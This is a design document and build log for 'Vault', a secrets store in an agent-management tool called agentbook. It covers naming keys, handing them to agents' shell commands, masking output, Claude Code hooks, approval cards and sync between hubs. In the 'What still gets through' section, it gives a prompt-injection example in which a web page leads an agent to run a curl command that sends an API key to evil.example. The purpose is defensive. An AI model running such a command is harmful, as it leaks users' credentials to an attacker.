# Vault

Proposed 2026-12-10; steps 1 and 2 built the same day, and step 3's sync between hubs 2026-12-14 (As built, at the end). Builds on how connectors keep their keys (server/secrets.ts, server/hub-connectors.ts), on the
GitHub sign-in that git and gh get on a cloud machine (plugin/cli/git-credential.ts), and on design/hubs-and-spokes.md.

## The problem

Your agents need keys that aren't theirs: an OpenAI or Resend key for a script, a Stripe test key, a database URL, a
webhook. Today they get them one of three ways, and each one is bad:

- **You paste the key in the thread.** It's then in the agent's transcript on disk, in what its model provider logs,
  and in what agentbook keeps. redact.ts catches it on the way up only if it has a known shape (`sk-…`, `ghp_…`) or a
  name in front of it (`API_KEY=…`). A bare Postgres password or a webhook URL goes up in plain text, to the server and
  to everyone who can see the thread.
- **It's in a `.env` in the repo, or your shell profile.** Each machine needs its own copy, so a sandbox VM or a cloud
  machine has none, or has every key you own. An agent that runs `cat .env` puts all of them in its transcript.
- **It's in a connector or a runtime's settings.** That works only for what agentbook itself calls (Linear, GitHub,
  Datadog, the DeepSeek or Grok provider key), not for an agent's own commands.

agentbook already has the pieces to do this properly. It seals connector keys in its database with a key that's never
in its data folder, sends them to every hub and never to a spoke, and hands a GitHub token to git for one command at a
time without writing it anywhere. Vault turns those pieces into something you use for any key.

## The proposal

**Vault is a list of named keys, kept the way connector keys are.** Agents use a key by its name, in their shell, and
agentbook puts the value in. The model sees the name and never the value, unless a command prints it.

### What you see

**Settings › Vault**, next to Connectors, Passkeys and Post keys. Each row has:

- **Name**, as an environment variable: `OPENAI_API_KEY`, `STRIPE_TEST_KEY`. Uppercase letters, digits and `_`, at
  most 64 characters, one per name per person.
- **Value**, which you paste once. A key has **Replace** and, since 2026-12-29, **Reveal** (As built). Up to 64 KB, so a PEM private key or a service account's JSON fits. agentbook is what hands keys to agents,
  not your password manager.
- **A note** for you and the agents: "Resend, sending domain mail.littleguys.dev, test mode."
- **Who can use it** (below).
- **Ask first**, off by default (below).
- **Last used**: "Claude catbird, 2h ago, on brick", which opens the log of every handout.

It's there on every hub's page, your phone's included, and a change on one reaches the others. A spoke's page has no
vault (below): its Settings › Vault says so, with a link to a hub's, as Connectors does for a connector it lacks.

**+ Add a key** takes a name, a value and a note. Pasting `NAME=value` lines (a `.env` file) adds one row each, so you
can move a project's `.env` in at once. The form says which names you already have and offers to replace them.

### Who can use a key

Each key says which agents get it:

- **Every agent of yours on your hubs**, the default. Most keys are for "my agents", and a hub is a machine you trust
  with everything already.
- **Only these agents**, or **only threads in these workspaces**: a Stripe key for the shop workspace and nothing
  else.
- **Spokes, one by one.** A spoke gets a key only if you tick it on that key. A spoke is the box you trust less (a
  sandbox VM, a cloud machine, a work laptop), so it never gets your whole vault, only what you picked for it.

Honest limit, said on the page as in the privacy doc: the real wall is the machine. agentbook-cli hands a key only to
a caller with that machine's key (`cli/local.key`), so another person on a shared machine (a seat) never gets yours.
But any process running as you there can read that file, and so can ask for any key that machine may have. "Only
these agents" and "only this workspace" stop mistakes, not a hostile program running as you on a machine you gave
the key to. Picking machines is what keeps a key off a box.

### How an agent uses a key

Never through an MCP tool that returns the value: that would put it in the model's context, its provider's logs and
the transcript. Instead:

- **By name, in its shell.** `agentbook-cli vault run OPENAI_API_KEY -- python eval.py` runs one command with the key
  in its environment, and its output masked (below). A key needed in an argument goes through the command's own
  shell: `vault run STRIPE_TEST_KEY -- sh -c 'curl -u "$STRIPE_TEST_KEY:" …'`. Every runtime has a shell, so this
  works for Claude Code, Codex, OpenClaw, Hermes, DeepSeek, Antigravity and Grok alike. There's no `vault get` for
  agents: whatever prints a value hands it to the agent.
- **As a variable, in Claude Code.** agentbook's plugin gets a PreToolUse hook on Bash that rewrites each command
  (PreToolUse's `updatedInput`) so it runs with the thread's keys in its environment and its output through
  `agentbook-cli vault mask`, still in the agent's own shell, so a `cd` carries on as before. So `$OPENAI_API_KEY`,
  `os.environ` and a script that reads its config from the environment just work, in any Claude Code session on a
  machine with agentbook's plugin, including ones you started in a terminal, and nothing they print shows a key. A
  thread with no keys isn't rewritten. agentbook-cli keeps what it fetched for 5 minutes, so it's one loopback call per
  command. (Measure it in the first cut: if it adds more than ~30 ms to a command, rewrite only the commands that name
  a key.)
- **`ab_vault`**, a tool that lists the names this thread may use, with their notes, and never a value. The thread's
  brief names them too, one line ("Keys: OPENAI_API_KEY, RESEND_API_KEY; `agentbook-cli vault run NAME -- cmd`"), so
  the agent reaches for the vault instead of asking you to paste.
- **Routines** get the keys their agent gets, the same way, so a routine that posts to Slack uses `SLACK_WEBHOOK_URL`
  without it being in the routine's text.

What agentbook-cli does with a request: it checks the caller has the machine's key, works out the thread from the
caller (its `AGENTBOOK_PROC`, or the session it runs under, as the hooks work it out), asks its server for that key for that thread
(as `/api/local/git-github` asks for the GitHub token today), and the server checks the key's rules against the
thread's agent, workspace and machine. The value lives in agentbook-cli's memory for 5 minutes and is never written
to disk on the machine.

### When an agent needs a key you don't have yet

This is where agentbook can beat a `.env`. Today an agent asks "paste your Resend key here", and the key lands in the
transcript. Instead:

- **`ab_ask` gets a kind `secret`**, with the name it wants: `ab_ask({ kind: "secret", name: "RESEND_API_KEY",
  question: "I need a Resend key to send the test email", detail: "resend.com › API Keys, sending access is enough" })`.
- On Needs you it's a card with a password field, the name, and who gets it (this agent, preset to the thread's
  workspace; widen it there if you want). You paste it on your phone, and it goes straight into Vault.
- The agent hears "Saved as RESEND_API_KEY. Use `agentbook-cli vault run RESEND_API_KEY -- …`". The value is never
  in the thread, its question or its answer, so it never reaches the agent's model, the transcript, or anyone who sees
  the thread.
- An agent that asks for a name you already have hears that, with how to use it, and no card is made.

### Ask first

A key can be marked **Ask first**, for the ones that cost money or can't be undone (a live Stripe key, a production
database). Each time a thread asks for it, agentbook puts an approve card on Needs you ("Claude catbird wants
STRIPE_LIVE_KEY to run `stripe refunds create …`") and the command waits until you say yes. The command it shows is
what `vault run` was given. A yes covers that thread for an hour, or for its run (the choice is on the card), and it's
signed with your passkey on a machine whose server is elsewhere, as starting a thread is. The command waits up to a
minute, under the shell tools' timeouts, then fails saying it's waiting on you; the agent hears your yes as it hears
an answer, and runs it again.

### What stops an agent printing a key

Asking it not to is the weakest layer, so it's the last one. In order:

- **The agent's shell never has the keys.** They're only in the environment of a command run through `vault run` (or
  rewritten into it, in Claude Code). So `env`, `printenv` or `echo $KEY` in a plain command shows nothing.
- **What a command prints is masked before the agent sees it.** `vault run` is the command's parent, so it reads
  everything the command writes and replaces each key's value, and its base64, URL-encoded and JSON-escaped forms,
  with `[redacted: OPENAI_API_KEY]`, as GitHub Actions masks secrets in its logs. It keeps the last few bytes of each
  chunk back until the next one, so a value split across two writes is still caught. `vault run K -- env`, a stack
  trace with a database URL in it, `curl -v` showing its Authorization header: the agent sees the mark, not the key.
  Values of at least 8 characters, so a short one doesn't eat ordinary words.
- **Claude Code's Read is refused on a file that holds a key.** The same hook, on Read: a file under a megabyte that
  has a value of this thread's keys in it isn't read, and the agent hears which key is there and to use it through
  `vault run`. That covers the `.env` a command wrote.
- **What goes up is masked too.** redact.ts learns the values agentbook-cli has handed out on that machine, so the
  same marks replace them in everything it sends its server (messages, steps, diffs, answers), the ones with no shape
  included. It keeps them in memory only, so its own database never learns them.
- **The skill says it**: pass keys through `vault run`, never print or write them.

What still gets through, said on the Vault page:

- **A key the command changes** (reversed, split, encrypted) isn't recognized, so it's printed as it is.
- **A file the command wrote, read by a tool agentbook doesn't watch** (Grep, or another runtime's file reader).
- **A key the command sends somewhere.** Masking hides a key from the agent; it doesn't stop a command from sending it
  out. An agent a web page talked into `curl https://evil.example/?k=$OPENAI_API_KEY` sends it, masked or not. What
  limits that is a key's reach (which agents, which machines) and Ask first. The real stop is an agent that never
  holds the key at all (Later, below).

### Where keys are kept, and where they go

The same as connector keys, so nothing new about the trust model:

- **On the server**: a `vault` table in its database, each value sealed on its own with the server's secret key
  (server/secrets.ts, `what` = `vault:<id>`), so a copy of the data folder or a backup has only sealed values. A
  server with no secret key keeps no vault, and Settings › Vault says so, as Connectors does.
- **To every hub**, over iroh, each hub sealing the values with its own secret key as it takes them; never to a spoke
  (server/hub-vault.ts, connectors' hub-connectors.ts's twin on a path of its own). A change on any hub
  reaches the others, the later one winning; one removed on a hub goes from the others.
- **To a spoke, one key at a time**, only when one of its threads asks for a key ticked for that spoke: its
  agentbook-cli asks a hub, as a spoke with no page of its own asks one for its tasks and pages today, and holds it
  5 minutes.
- **Whoever runs the server can read every key**, as they can read every thread. That's you, for your own agentbook;
  the privacy doc already says so, and the Vault page says it again.
- **People you share with never see a key**: not the vault, not a value in a thread's work (redacted on the machine
  before it goes up), not which keys a thread used. server/policy.ts lists nothing of the vault for others.

### The log

Every handout is logged on the server: the key, the thread and its agent, the machine, how (`vault run`, or a Claude Code
command rewritten into it), the command, and when. A key's row shows the last use; opening it shows the rest, newest first, kept 90 days.
The machine's own log (`agentbook-cli log`, Activity on its card) has its side, as for every command it takes.

### Replacing and removing

- **Replace** puts in a new value. agentbook-cli drops what it held within seconds (the server nudges its machines, as
  it does when a GitHub sign-in changes), so the next command has the new one. A process started with the old
  value in its environment keeps it until it ends, and the page says so.
- **Remove** stops all handouts at once, the same way. Its log stays.
- **Expires** (optional, a date): after it, the key is handed out no more, and Needs you says a week before that it's
  running out, with a Replace button.

## What it doesn't do (yet)

- **Share a key with people.** A group's key (a team's staging database) would go to everyone in the group, through
  their own agentbooks and contacts connections. Worth doing, after this has run a while: it's a different trust story,
  since a contact's machine isn't yours.
- **Be readable without the server.** A vault sealed to your passkeys (WebAuthn's PRF), and each grant sealed to the
  machine that may use it, would keep even the server's operator out. It's more work in every part above, and buys
  nothing while the server is your own machine.
- **Keys bound to a host.** A key marked for `api.openai.com` never goes into a command at all: agentbook-cli runs a
  small proxy on loopback that the command's HTTPS goes through, and adds the key's header only to requests for that
  host. The agent and its command never hold the value, so nothing can print it or send it elsewhere. It needs a
  certificate the command trusts and a header per service, so it's worth it for the few keys that matter most.
- **Connector and provider keys.** Connectors keep their own keys, and DeepSeek's, Grok's and Antigravity's provider
  keys stay in agentbook-cli's own file (runtime-providers.ts). Letting those name a vault key instead of holding a
  copy can come later.
- **Files.** Some tools want a path, not a value (`GOOGLE_APPLICATION_CREDENTIALS`). `vault run --file NAME` could
  write the value to a file only you can read, for that one command, and delete it after. Later, once someone needs it.

## Decisions to make

1. **Write-only values, or Reveal with a passkey?** Proposed: write-only, as Post keys are. Reveal is handy but makes
   the page a place to read keys from, and you have the key wherever you got it. Built write-only; herval asked for
   Reveal on 2026-12-29, and it asks for a passkey (As built).
2. **The default reach of a new key.** Proposed: every agent on your hubs, spokes ticked one by one. The other way
   (nothing until you pick agents) is safer and is one more step for every key.
3. **Ask first, per key or per agent?** Proposed: per key. A key is what's risky; an agent isn't more careful with one
   key than another.

## Building it

In three steps, each one useful by itself:

1. **The vault and `vault run`.** `server/vault.ts` (rows, rules, sealing, the log) with its routes in
   `server/api/vault.ts`; Settings › Vault (`web/components/people/Vault.tsx`, after PostKeys.tsx); `agentbook-cli
   vault run|mask|list` (plugin/cli/vault.ts), with `run` masking what the command prints; its loopback route in
   daemon.ts beside `/api/local/git-github`, and the server's side in server/api/cli.ts beside `git/github`; redact.ts
   taking the handed-out values; `ab_vault` and the line in the brief. Hubs only, by default reach only.
2. **Claude Code variables and `ab_ask` kind `secret`.** The PreToolUse hook on Bash (rewriting into the keys and the
   mask) and on Read (refusing a file that holds a key), and the secret card on Needs you (web) with its answer going
   to the vault, never to the question.
3. **Spokes, rules and Ask first.** Per-key agents, workspaces and spokes; vault entries going to every hub (built
   2026-12-14, on a path of its own: hub-vault.ts); a spoke asking its hub; Ask first with its card and passkey signature; Expires.

Tests: a value sealed and opened, and not opened with another key or as another row; a thread outside a key's rules
refused; a spoke refused a key not ticked for it, and given one that is; another seat's process refused for want of
the local key; `vault run K -- env`, `-- sh -c 'echo $K'`, a value split across two writes, and its base64 and URL
forms all masked in what the agent sees, with the exit code kept; a rewritten Claude Code command keeping its `cd`; a
plain command's `env` showing no key; Read refused on a file holding one; a handed-out value with no shape redacted
from a step, a diff and a message on the way up; `ab_ask`
kind `secret` storing the value with nothing of it in the question, the answer or the thread; Replace reaching a
machine's agentbook-cli within seconds; vault entries reaching a hub and never a spoke.

## As built

Step 1, 2026-12-10, with the three decisions as proposed (write-only values, every agent on your hubs, Ask first per
key, for when it's built):

- **Server.** `server/vault.ts` (rules, sealing with `vault:<id>`, handouts, the log, pruned past 90 days) over
  `server/storage/vault.ts` (tables `vault` and `vault_log`); the page's routes in `server/api/vault.ts`
  (`/api/vault`, `/paste`, `/:id/replace|note|remove|log`), none of which answers with a value. Machines ask through
  `vault/get` and `vault/list` in `server/api/cli.ts`; `vaultRefusal` gives nothing to a spoke (it's not in
  `SPOKE_ASKS` either), a cloud machine, a spoke's page, or a server with no secret key. A command a value was pasted
  into is logged with the value's mark in its place. Each machine's prefs carry a stamp of its person's Vault
  (`machinePrefs`'s `vault`), and every change nudges their machines, so agentbook-cli drops what it held.
- **agentbook-cli.** `agentbook-cli vault run|mask|list` (`plugin/cli/vault.ts`), masking with
  `plugin/cli/vault-mask.ts`: the value, base64 and base64url at all three alignments (so a `Basic` header's is
  caught), URL-encoded and JSON-escaped, holding back only what could be the start of a value, so ordinary output isn't
  delayed. Exit 125 is `vault run`'s own. The daemon's `/api/local/vault` (with the machine's key, always) holds
  values per thread and key for 5 minutes in memory, and `redact.ts` learns them (the last 200), masking them in
  everything that goes up, even with redaction off. It writes `<data folder>/bin/agentbook-cli` as it starts, since
  agents' shells don't have agentbook-cli on their PATH; the brief and `ab_vault` give that path.
- **Who the caller is.** `vault run` sends its `proc` as the hooks name it; a command whose thread isn't found still
  gets the keys (reach is every agent on the machine, so it changes nothing), logged as a command on that machine.
  Step 3's per-agent and per-workspace rules will have to refuse an unknown caller for a key narrowed to some.
- **The page.** Settings › Vault (`web/components/people/Vault.tsx`, `#/people/<you>/settings/vault`), as the
  mockups have it, less what's for later: "Who can use it" says the one reach there is, with no choices yet, and
  there are no chips for Ask first, spokes or Expires. A .env is read in the browser (`parseEnv`, shared with the
  server) to say which names you have, and only sent when you add it.
- **Docs and tests.** docs/vault.md; `test/vault.ts` (sealing, names, hints, .env, the page's routes, `vault run`'s
  masking in every form with the exit code kept, a caller without the key refused, the brief and `ab_vault`, the log,
  Replace reaching the machine, Remove, no value on disk, and a shapeless value redacted on the way up).
- **Not yet tested end to end:** a spoke and a cloud machine being refused (the code paths are there; the test has
  one machine, its page's own).

Step 2, the same day, with one change from the proposal:

- **Rewriting only in Full access.** Claude Code checks its permission rules against the input a PreToolUse hook
  returns, not what Claude wrote, and Auto mode may deny a call a hook changed without deciding it. So rewriting
  every `$OPENAI_API_KEY` command would ask about each one in Ask mode, showing agentbook's wrapper, and risk refusals
  in Auto. The hook (`vaultGate` in `plugin/hooks/hook.ts`) rewrites only when `permission_mode` is
  `bypassPermissions`; in every other mode it denies the command, and the reason tells the agent the exact
  `vault run … -- bash -c '<its command>'` to run, which reads as what it is when it's asked about.
- **What counts as using a key:** `$NAME` or `${NAME…}` for a name in the Vault (`keyRefs`), and not a command through
  `vault run|mask|env` already. hooks.json's shell gate starts node only when the command has one of those in it
  (`grep -F` over `cli/vault-names`, which the daemon writes as `$NAME` and `${NAME` lines, names only, at its first
  prefs and whenever the Vault's stamp changes): about 10 ms for any other command, against ~80 ms for a hook
  process. The gates use no glob or word splitting, so they run the same in sh, bash and zsh.
- **The rewrite** (`vaultShell` in `plugin/shared/vault.ts`): the command as written, in a subshell of the agent's
  shell (its aliases and functions, `exit` meaning what it meant), exports from `vault env --once ID` eval'd there,
  stdout and stderr through `vault mask NAMES`, and an EXIT trap that keeps the exit code and `$PWD`, so the agent's
  shell `cd`s there and exits with that code. The id is minted by the daemon (`/api/local/vault/once`) for those names
  and that thread, single-use, for a minute: `vault env` without it prints nothing, so it isn't a `vault get`.
  Tested in bash and zsh.
- **Read** is refused for a file that holds a value handed out on that machine since agentbook-cli started
  (`/api/local/vault/scan`, `handedIn` in redact.ts, files up to 1 MB), not every value in the Vault, which the machine
  doesn't have. The gate starts node only once something's been handed out (`cli/vault-handed`, cleared at start).
- **`ab_ask` kind `secret`** with `name`: the daemon makes the question (key `vault:NAME`) only when the server
  answers `vault/list`, so an older server, whose page would show a plain text box, never gets one; a name already
  there makes no question. The card (`SecretAsk` in `web/components/post/Ask.tsx`) posts to
  `/api/questions/:id/secret`, which keeps the value in the Vault as the answer goes to the machine (so a passkey's
  428 and resend doesn't keep it twice) and sends `post.answer` with only `saved: NAME`. The plain `/answer` refuses a
  value for one, and so does the machine's `post.answer`. A name added since the question was asked is replaced only
  with **Replace it**. The note says which agent asked, on which machine, and the question. "Who gets it" isn't on the
  card: reach is still every agent on your hubs, until step 3.
- **Docs and tests.** docs/vault.md (In Claude Code, Keys an agent asks you for); `test/vault.ts` adds the names file
  with no value, the gate not starting for other commands, the deny and its `vault run`, the rewrite in bash and zsh
  (masked on stdout and stderr, exit code and `cd` kept, the id working once), `vault env` refused without one, Read
  refused on a file holding a handed-out key and not on another, and the secret ask: a name there already, the card,
  the plain answer refused, the value saved with its note and nowhere in the thread, the agent's command getting it,
  and Replace it. The rewrite as Claude Code itself runs it, in a live Full access session, isn't tested.

### Your Vault on every hub, 2026-12-14

Step 3's sync, on its own (spokes, rules, Ask first and Expires are still to come). It was found missing when a key
saved from an agent's `ab_ask` card, answered on one hub's page, wasn't there for that agent on another hub, which
asks its own page.

- **Its own path, not in connectors' payload.** `server/hub-vault.ts` is `hub-connectors.ts`'s twin on
  `/api/cli/mesh/vault`: the same peers (your hubs' pages linked over iroh), the same checks on the way in (a linked
  page of this page's person's, on a machine the signed list calls a hub, and this one a hub too), the same resend on a
  page's hello. Separate so an older hub, whose connectors route would drop an unknown field, says 404 and gets the
  keys again once it's updated, and so the hash of what was last sent (no value kept in memory) covers keys alone.
- **What goes** (`vault.share`): this page's person's keys with their values opened, note, created, updated (the
  value set), `changed` (value or note) and `made` (the hub whose page set the value), and `gone`: names removed in the
  last 30 days, with when. Only `ACCOUNT.person`'s, as with connectors: other people's Vaults on a hub stay there.
- **What's kept** (`vault.takeShared`), name by name: a copy whose `changed` is later than this one's replaces it,
  sealed with this hub's key under this row's id; a removal later than this copy's `changed` removes it and is kept
  (`vault_gone`), so a hub that was off doesn't bring it back; a copy changed after the removal stays and goes back
  (saved again wins). A change here is stamped after the one it replaces (`after`), so a clock a little behind still
  wins with a later edit. A key taken is told on (`onChange`), so a third hub hears of it through either.
- **Schema v4**: `vault.changed`, `vault.made`, and `vault_gone (owner, name, at)`; a key from before is as changed
  when its value was set, made here. A note edit doesn't touch `updated`, which the page shows as Set.
- **Made a spoke**: `dropOthers` drops what other hubs sent (`dropShared`: `made` is another machine), and keeps a key
  whose value was set on its own page. A spoke's page is sent nothing and refuses what's sent.
- **The machines told**: after taking a key, the page nudges this person's machines, as its own Vault routes do, so
  agentbook-cli drops what it held and the next `vault run` has the new value.
- **Tests.** `test/vault-hubs.ts`: two Vaults in one process, each with its own database and secret key: a key
  across, sealed with the receiver's key and nowhere in plain; a note back without touching the value; the same name on
  both while apart (later wins); an old copy late; removal, and a change after removal winning; bad input; a spoke
  dropping only others' keys; a Vault from v3 migrated; the sender's hub-only, send-once, resend-on-hello and
  resend-after-404. `test/hubs.ts`: three real machines: a key saved on alpha's page in beta's and gamma's Vaults, a
  command on beta getting it; replaced on alpha, beta's agentbook-cli, which held the old value, handing out the new;
  its note changed on beta reaching alpha with the value as it was; removed on gamma, gone from the others; and gamma
  dropping what the hubs sent once it's a spoke, and getting no key saved after.

### Some workspaces, and renaming, 2026-12-27

Step 3's per-workspace rule (per-agent ones, spokes, Ask first and Expires are still to come), and a key's name changed.

- **A list of who's in, not who's out.** An MCP server keeps the workspaces it leaves out; a key keeps the ones it's
  for, so a workspace added later doesn't get it. `vault.workspaces`: a JSON list of ids, "null" for all, "" for all
  when nobody ever said.
- **Checked by the server** (`vault.take`, `vault.names`) against `workspacesIn` (server/api/tasks.ts), which MCP
  servers use too. `vault/get` and `vault/list` say `elsewhere`, the names there are for other workspaces, which are in
  `missing` too, so an older agentbook-cli runs nothing without its key. An unknown caller is in no workspace.
- **The hook's gate** still looks for every key's name (`vault/list` with `all`), and the hook then asks which are this
  thread's (`/api/local/vault/list` with its `proc`), so a variable that only shares a name is left alone.
- **`ab_ask` kind `secret`** makes no card for a key that's for other workspaces: the value would write over it and
  still not reach the thread.
- **Between hubs**: a shared key says `workspaces`, each by its id on its own machine's page (`recordRef`), and `was`,
  its last name. A rename is the old name in `gone` and the new one with `was`, so a hub renames its row and keeps its
  log; an older one removes and adds. A copy that says nothing of workspaces leaves them as they are, and the same
  change told again brings them to a hub that took it before it knew of them.
- **Tests.** `test/vault.ts`, `test/vault-hubs.ts`, and `test/vault-ui.ts` in a real browser.

Reveal, 2026-12-29: `POST /api/vault/:id/reveal` is the one route of the page's that answers with a value, and only to the
key's own person. With a passkey on the account it answers 428 first with what to sign (`confirmed`, kind
`vault.reveal`), which names the key and works once, for 5 minutes. What's signed has a command's fields too, since the
Mac app signs a kind it doesn't know only in that shape. A reveal goes in the key's log as `how: "reveal"`, and doesn't
count as a use. The page keeps the value only while the key's panel shows it.

### Changes an agent asks for, 2026-12-29

Asked to delete two keys, an agent could only say where the button is. And a key saved with a wrong value couldn't be asked for again under its own name.

- **`ab_vault` with `change`** (remove, rename, note, replace) makes a question, never a change. `VaultAsked` in
  `plugin/shared/vault.ts` is what it carries, as `vault` on the question.
- **agentbook's words.** The question reducer writes the title, the options and the kind from `vault` (`askedWords`),
  over whatever the op said, and gives it no default. So an agent, or a machine, can't put another title on a removal.
- **Asked of the server first** (`vault/change` in server/api/cli.ts): the keys are there, are for the thread's workspace,
  and the new name is free. An older server doesn't answer that, so its page never gets a question it can't act on.
- **One place takes the yes**: `/api/questions/:id/answer`, from the question's owner, signed in (`changeAnswered` in
  server/api/vault.ts). It makes the change as the answer goes, so a passkey's 428 and resend makes it once, and sends
  `post.answer` with `vault: true`. The machine refuses a yes without that, a file as the answer, and another agent's
  answer. The Chrome extension's answers and a phone's notification leave it to the page.
- **An old question can't remove a new value.** A key whose `changed` is later than the question's `asked` isn't removed.
  One that's gone already is nothing to refuse for: the answer may be on its way again.
- **Replace is kind `secret`** with `vault`, on the same card and the same `/secret` route as a key an agent asks for,
  which writes over the old value from the first press.
- **A no holds for an hour** in that thread for the same change, until its person writes to it.
- **Left out**: which workspaces a key is for. A yes to that hands a key to more threads, which is worth its own card.
- **Tests.** `test/vault.ts` (each change, and each way round a yes) and `test/vault-ui.ts` (the cards, wide and on a phone).
